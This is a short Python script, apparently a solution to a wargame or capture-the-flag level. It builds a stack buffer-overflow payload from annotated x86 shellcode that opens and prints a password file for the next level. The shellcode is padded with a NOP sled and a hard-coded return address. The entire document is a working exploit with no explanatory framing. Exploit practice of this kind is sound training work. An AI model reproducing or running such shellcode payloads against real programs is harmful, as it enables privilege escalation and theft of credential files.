import struct
import sys

shellcode = (
    "\x68\x61\x73\x73\x00"  # push 0x00737361  ; "ass\0"
    "\x68\x34\x2f\x2e\x70"  # push 0x702e2f34  ; "4/.p"
    "\x68\x76\x65\x6c\x30"  # push 0x306c6576  ; "vel0"
    "\x68\x73\x2f\x6c\x65"  # push 0x656c2f73  ; "s/le"
    "\x68\x75\x73\x65\x72"  # push 0x72657375  ; "user"
    "\x68\x74\x6d\x70\x2f"  # push 0x2f706d74  ; "tmp/"
    "\x68\x00\x00\x00\x2f"  # push 0x2f000000  ; "\0\0\0/"
    "\x89\xe3"              # mov ebx, esp
    "\x83\xc3\x03"          # add ebx, 3        ; ebx -> "/tmp/users/level04/.pass\0"
    "\x31\xc9"              # xor ecx, ecx      ; O_RDONLY = 0
    "\x31\xd2"              # xor edx, edx
    "\xb8\x05\x00\x00\x00"  # mov eax, 5        ; sys_open
    "\xcd\x80"              # int 0x80

    "\x89\xc3"              # mov ebx, eax      ; ebx = fd
    "\x89\xe1"              # mov ecx, esp      ; ecx = buffer ptr
    "\x83\xe9\x20"          # sub ecx, 32       ; move buffer below path string
    "\xba\x00\x01\x00\x00"  # mov edx, 256      ; read up to 256 bytes
    "\xb8\x03\x00\x00\x00"  # mov eax, 3        ; sys_read
    "\xcd\x80"              # int 0x80

    "\x89\xc2"              # mov edx, eax      ; edx = bytes_read
    "\xbb\x01\x00\x00\x00"  # mov ebx, 1        ; stdout
    "\xb8\x04\x00\x00\x00"  # mov eax, 4        ; sys_write
    "\xcd\x80"              # int 0x80

    "\x31\xdb"              # xor ebx, ebx
    "\xb8\x01\x00\x00\x00"  # mov eax, 1        ; sys_exit
    "\xcd\x80"              # int 0x80
)

raw_addr = 0xffffdda8
ret_addr = struct.pack("<I", raw_addr)
offset = 156


nop_sled = "\x90" * (offset - len(shellcode))
payload = nop_sled + shellcode + ret_addr

sys.stdout.write(payload + "\n")
sys.stdout.flush()



